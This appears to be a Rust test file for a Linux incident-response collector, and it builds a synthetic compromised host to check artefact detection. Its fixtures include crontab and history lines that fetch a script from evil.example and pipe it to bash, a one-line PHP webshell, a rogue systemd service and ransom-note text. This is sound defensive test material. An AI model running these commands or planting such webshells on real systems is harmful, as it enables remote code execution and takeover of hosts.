//! 合成 Linux 根目录端到端测试：注入 Ctx.root 验证采集器行为与 TLSC 产物。
//! 全量管线依赖 Unix 路径语义（事件里的路径由宿主拼出），仅在 unix 上运行；
//! 时间窗过滤（since_filter_applies）与平台无关，在任意平台运行。

use std::fs;
use std::path::Path;

#[cfg(unix)]
use serde_json::Value;
use tl_core::runner::run_all;
use tl_core::Ctx;
#[cfg(unix)]
use tl_core::Status;
use tl_core::testutil::TempRoot;
use tl_linux::collectors;

/// 临时根目录，离开作用域（含断言失败）时自动删除
fn temp_root(tag: &str) -> TempRoot {
    TempRoot::new(&format!("tl-linux-test-{tag}"))
}

fn w(dir: &Path, rel: &str, content: &str) {
    let p = dir.join(rel);
    fs::create_dir_all(p.parent().unwrap()).unwrap();
    fs::write(p, content).unwrap();
}

#[cfg(unix)]
fn wb(dir: &Path, rel: &str, content: &[u8]) {
    let p = dir.join(rel);
    fs::create_dir_all(p.parent().unwrap()).unwrap();
    fs::write(p, content).unwrap();
}

/// 构造合成主机（web-01）：SSH 成功/失败/无效用户、sudo、wtmp、Webshell、进程、监听、cron、docker
#[cfg(unix)]
fn build_host(root: &Path) {
    w(root, "etc/hostname", "web-01\n");
    w(
        root,
        "etc/os-release",
        "PRETTY_NAME=\"Ubuntu 22.04.3 LTS\"\n",
    );
    // shadow 故意缺失 → ln_account 应 degraded
    w(
        root,
        "etc/passwd",
        "root:x:0:0:root:/root:/bin/bash\nwww-data:x:33:33::/var/www:/usr/sbin/nologin\nshain:x:1000:1000::/home/shain:/bin/bash\n",
    );
    w(
        root,
        "etc/crontab",
        "# m h dom mon dow user cmd\n*/5 * * * * root curl http://evil.example/x.sh|bash\n",
    );
    w(
        root,
        "var/log/auth.log",
        "Oct 13 22:01:01 web-01 sshd[111]: Accepted password for root from 10.0.0.8 port 51234 ssh2\n\
         Oct 13 22:01:05 web-01 sshd[111]: Failed password for invalid user admin from 185.1.2.3 port 40001 ssh2\n\
         Oct 13 22:01:06 web-01 sshd[111]: Invalid user admin from 185.1.2.3 port 40001\n\
         Oct 13 22:02:00 web-01 sudo: shain : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/bin/cat /etc/shadow\n\
         Oct 13 22:03:00 web-01 CRON[99]: (root) CMD (curl http://evil.example/x.sh|bash)\n",
    );
    // wtmp：一条成功交互登录
    let mut rec = vec![0u8; 384];
    rec[0..2].copy_from_slice(&7i16.to_le_bytes());
    rec[4..8].copy_from_slice(&2222i32.to_le_bytes());
    for (i, b) in b"pts/1\0".iter().enumerate() {
        rec[8 + i] = *b;
    }
    for (i, b) in b"shain\0".iter().enumerate() {
        rec[44 + i] = *b;
    }
    for (i, b) in b"192.168.1.9\0".iter().enumerate() {
        rec[76 + i] = *b;
    }
    rec[340..344].copy_from_slice(&1760366933_i32.to_le_bytes());
    wb(root, "var/log/wtmp", &rec);
    rec[0..2].copy_from_slice(&6i16.to_le_bytes()); // LOGIN_PROCESS：btmp 在部分发行版的实际类型
    wb(root, "var/log/btmp", &rec);
    // /proc：监听 + 连接 + 1 号进程
    w(
        root,
        "proc/net/tcp",
        "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n\
           0: 00000000:0016 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 9001 1 0000 100 0 0 10 0\n\
           1: 0100007F:0035 0B00A8C0:ABCD 01 00000000:00000000 00:00000000 00000000     0        0 9002 1 0000 100 0 0 10 0\n",
    );
    w(root, "proc/stat", "cpu  1 2 3\nbtime 1760000000\n");
    w(root, "proc/uptime", "12345.67 89000.00\n");
    w(root, "proc/1/comm", "systemd\n");
    wb(root, "proc/1/cmdline", b"/sbin/init\x00--system\x00");
    w(root, "proc/1/status", "Name:\tsystemd\nUid:\t0\t0\t0\t0\n");
    // stat：comm 后第 2 字段 ppid=0；第 22 字段 starttime=f[19]=77
    w(
        root,
        "proc/1/stat",
        "1 (systemd) S 0 1 1 0 -1 4194560 9000 200 300 400 5 6 7 8 0 0 1 0 77 0 0 0 0 0 0\n",
    );
    // Webshell：命中强特征；正常文件保持 clean
    w(root, "var/www/html/sh.php", "<?php assert($_REQ[cmd]); ?>");
    w(root, "var/www/html/index.php", "<?php echo 'hello'; ?>");
    // 账户痕迹
    w(
        root,
        "root/.ssh/authorized_keys",
        "ssh-rsa AAAAKEy1 user@laptop\n",
    );
    w(
        root,
        "home/shain/.bash_history",
        "wget http://evil.example/a.sh\nbash a.sh\n",
    );
    w(
        root,
        "etc/systemd/system/evil.service",
        "[Service]\nType=simple\nExecStart=/tmp/.x/agent\n",
    );
    // 勒索信（桌面 + Web 根）
    let n1 = ["HOW", "_TO_", "DECR", "YPT", ".txt"].concat();
    let c1 = [
        "ALL YOUR FILES HAVE BEEN ",
        "ENC",
        "RYPTED!
Contact: evil@onion.example
BTC: bc1qexample
",
    ]
    .concat();
    w(root, &format!("home/shain/Desktop/{n1}"), &c1);
    let n2 = ["READ", "_ME", ".html"].concat();
    let c2 = ["<html><body>files ", "encrypted, pay now</body></html>"].concat();
    w(root, &format!("var/www/html/{n2}"), &c2);
    // docker 容器
    let cid = "a1b2c3d4e5f6a7b8c9d0e1f2a3b4c5d6e7f8a9b0c1d2e3f4a5b6c7d8e9f0a1b2";
    w(
        root,
        &format!("var/lib/docker/containers/{cid}/config.v2.json"),
        r#"{"Name":"/nginx","Config":{"Image":"nginx:1.25"},"State":{"Running":true,"StartedAt":"2026-10-01T08:00:00Z"}}"#,
    );
}

#[cfg(unix)]
fn read_events(staging: &Path, module: &str) -> Vec<Value> {
    let text =
        fs::read_to_string(staging.join(format!("events/{module}.jsonl"))).unwrap_or_default();
    text.lines()
        .filter(|l| !l.trim().is_empty())
        .filter_map(|l| serde_json::from_str(l).ok())
        .collect()
}

#[test]
#[cfg(unix)]
fn synthetic_host_full_pipeline() {
    let root = temp_root("host");
    build_host(&root);
    let staging = temp_root("staging");

    let mut ctx = Ctx::real("web-01".into());
    ctx.root = root.to_path_buf();
    ctx.real_root = false;

    let result = run_all(&staging, &ctx, collectors::all());

    // ---- 状态断言 ----
    let stat = |id: &str| result.stats.iter().find(|s| s.id == id).unwrap().clone();
    assert_eq!(
        stat("ln_account").status,
        Status::Degraded,
        "shadow 缺失应 degraded：{:?}",
        stat("ln_account").reason
    );
    assert!(stat("ln_account")
        .reason
        .as_deref()
        .unwrap()
        .contains("shadow"));
    assert_eq!(stat("ln_login").status, Status::Ok);
    assert!(
        stat("ln_login").items >= 5,
        "3 行 ssh + invalid + sudo + wtmp"
    );
    assert_eq!(stat("ln_host").status, Status::Ok);

    // ---- 登录事件 ----
    let logins = read_events(&staging, "ln_login");
    let types: Vec<&str> = logins.iter().map(|v| v["type"].as_str().unwrap()).collect();
    assert!(types.contains(&"ln_login.ssh_ok"), "{types:?}");
    assert!(types.contains(&"ln_login.ssh_failed"));
    assert!(types.contains(&"ln_login.invalid_user"));
    assert!(types.contains(&"ln_login.sudo"));
    assert!(types.contains(&"ln_login.wtmp_session"));
    assert!(
        types.contains(&"ln_login.btmp_failed"),
        "btmp 不得按 wtmp 的 USER_PROCESS 类型过滤"
    );
    let ok = logins
        .iter()
        .find(|v| v["type"] == "ln_login.ssh_ok")
        .unwrap();
    assert_eq!(ok["data"]["src_ip"], "10.0.0.8");
    assert_eq!(ok["data"]["user"], "root");
    assert!(ok["data"]["line"].as_str().unwrap().contains("Accepted"));
    let wtmp = logins
        .iter()
        .find(|v| v["type"] == "ln_login.wtmp_session")
        .unwrap();
    assert_eq!(wtmp["data"]["src_ip"], "192.168.1.9");

    // ---- Webshell 初筛 ----
    let scans = read_events(&staging, "ln_files");
    let sh = scans
        .iter()
        .find(|v| v["data"]["path"] == "/var/www/html/sh.php")
        .unwrap();
    assert_eq!(sh["data"]["suspect"], true);
    assert!(sh["data"]["features"]
        .as_array()
        .unwrap()
        .iter()
        .any(|f| f == "assert("));
    let idx = scans
        .iter()
        .find(|v| v["data"]["path"] == "/var/www/html/index.php")
        .unwrap();
    assert_eq!(idx["data"]["suspect"], false);

    // ---- 进程 / 监听 / cron ----
    let procs = read_events(&staging, "ln_process");
    let pid1 = procs.iter().find(|v| v["data"]["pid"] == 1).unwrap();
    assert_eq!(pid1["data"]["name"], "systemd");
    assert_eq!(pid1["data"]["ppid"], 0);
    assert_eq!(pid1["data"]["cmdline"], "/sbin/init --system");
    let listens = read_events(&staging, "ln_host");
    let listen: Vec<&Value> = listens
        .iter()
        .filter(|v| v["type"] == "ln_host.listen")
        .collect();
    assert!(listen.iter().any(|v| v["data"]["local"] == "0.0.0.0:22"));
    let cron = read_events(&staging, "ln_cron");
    assert!(cron.iter().any(|v| v["data"]["line"]
        .as_str()
        .unwrap()
        .contains("curl http://evil.example/x.sh|bash")));

    // ---- 账户 / 公钥 / 历史 / 服务 / 容器 ----
    assert!(read_events(&staging, "ln_account")
        .iter()
        .any(|v| v["type"] == "ln_account.login_users"));
    assert!(read_events(&staging, "ln_authkeys")
        .iter()
        .any(|v| v["data"]["key_count"] == 1));
    assert!(read_events(&staging, "ln_history")
        .iter()
        .any(|v| v["data"]["line"] == "wget http://evil.example/a.sh"));
    assert!(read_events(&staging, "ln_service")
        .iter()
        .any(|v| v["data"]["path"] == "/etc/systemd/system/evil.service"));
    let dockers = read_events(&staging, "ln_docker");
    assert_eq!(dockers.len(), 1);
    assert_eq!(dockers[0]["data"]["image"], "nginx:1.25");

    // ---- 勒索信（快照型分片）----
    let ransom_text = fs::read_to_string(staging.join("snapshots/ln_ransom.jsonl")).unwrap();
    let notes: Vec<Value> = ransom_text
        .lines()
        .filter(|l| !l.trim().is_empty())
        .filter_map(|l| serde_json::from_str(l).ok())
        .collect();
    assert_eq!(notes.len(), 2, "桌面 + Web 根各一封");
    assert!(notes.iter().any(|n| n["data"]["path"]
        .as_str()
        .unwrap()
        .contains(&["HOW", "_TO_", "DECR", "YPT", ".txt"].concat())));
    assert!(notes.iter().any(|n| n["data"]["content"]
        .as_str()
        .unwrap_or("")
        .contains("CRYPTED")));
    for n in &notes {
        assert!(
            tl_core::schema::is_registered(n["type"].as_str().unwrap()),
            "勒索信类型码未登记"
        );
        assert!(n["data"]["sha256"].as_str().is_some_and(|s| !s.is_empty()));
    }
    assert_eq!(
        result
            .stats
            .iter()
            .find(|s| s.id == "ln_ransom")
            .unwrap()
            .items,
        2
    );

    // ---- 类型码全部登记（schema 单一事实源互锁）----
    for module in [
        "ln_login",
        "ln_account",
        "ln_cron",
        "ln_host",
        "ln_startup",
        "ln_authkeys",
        "ln_history",
        "ln_netstat",
        "ln_process",
        "ln_files",
        "ln_service",
        "ln_docker",
    ] {
        for ev in read_events(&staging, module) {
            let t = ev["type"].as_str().unwrap();
            assert!(tl_core::schema::is_registered(t), "未登记类型码：{t}");
        }
    }

    // ---- manifest + 打包 ----
    let manifest = tl_core::Manifest {
        spec: tl_core::schema::SPEC.into(),
        tool: tl_core::ToolInfo {
            name: "tl-collector".into(),
            version: "test".into(),
        },
        host: tl_core::HostInfo {
            hostname: "web-01".into(),
            ip: vec!["10.0.0.5".into()],
            os: String::new(),
            arch: "x86_64".into(),
            tz: String::new(),
        },
        run: tl_core::RunInfo {
            started: "2026-10-13T14:00:00.000Z".into(),
            finished: "2026-10-13T14:00:01.000Z".into(),
            elevation: "root".into(),
            duration_ms: 1000,
            args: serde_json::json!({}),
        },
        collectors: result.stats.clone(),
        files: result.files.clone(),
    };
    fs::write(
        staging.join("manifest.json"),
        serde_json::to_vec_pretty(&manifest).unwrap(),
    )
    .unwrap();
    // 包写在根目录内，随 TempRoot 一起清理
    //（此前直接落在系统临时目录下且是固定名字，测试一失败就留下一个 bundle.tlsc.zip）
    let zip_path = root.join("bundle.tlsc.zip");
    tl_core::pack::pack(&staging, &zip_path).unwrap();
    let f = fs::File::open(&zip_path).unwrap();
    let zip = zip::ZipArchive::new(f).unwrap();
    let names: Vec<String> = zip.file_names().map(|s| s.to_string()).collect();
    assert!(names.contains(&"manifest.json".to_string()));
    assert!(names.contains(&"events/ln_login.jsonl".to_string()));
    // 采集器分片数 = 有产出的文件数
    assert!(!names.iter().any(|n| n.ends_with("ln_nonexist.jsonl")));
}

#[test]
fn since_filter_applies() {
    let root = temp_root("since");
    // 1970 年的旧登录 + 一条新登录
    w(
        &root,
        "var/log/auth.log",
        "Oct 13 22:01:01 web-01 sshd[111]: Accepted password for root from 10.0.0.8 port 51234 ssh2\n",
    );
    let old = chrono::Utc::now().timestamp() - 90 * 86_400;
    // 直接改 mtime 不影响 ssh 行时间过滤（行时间由 syslog 推断=今年），此处验证 in_window 语义：
    let mut ctx = Ctx::real("h".into());
    ctx.root = root.to_path_buf();
    ctx.real_root = false;
    ctx.since = Some(old);
    let staging = temp_root("since-staging");
    let result = run_all(&staging, &ctx, collectors::all());
    // syslog 行时间按“当前年 10 月 13 日”推断 > old → 应保留
    assert!(
        result
            .stats
            .iter()
            .find(|s| s.id == "ln_login")
            .unwrap()
            .items
            >= 1
    );
}
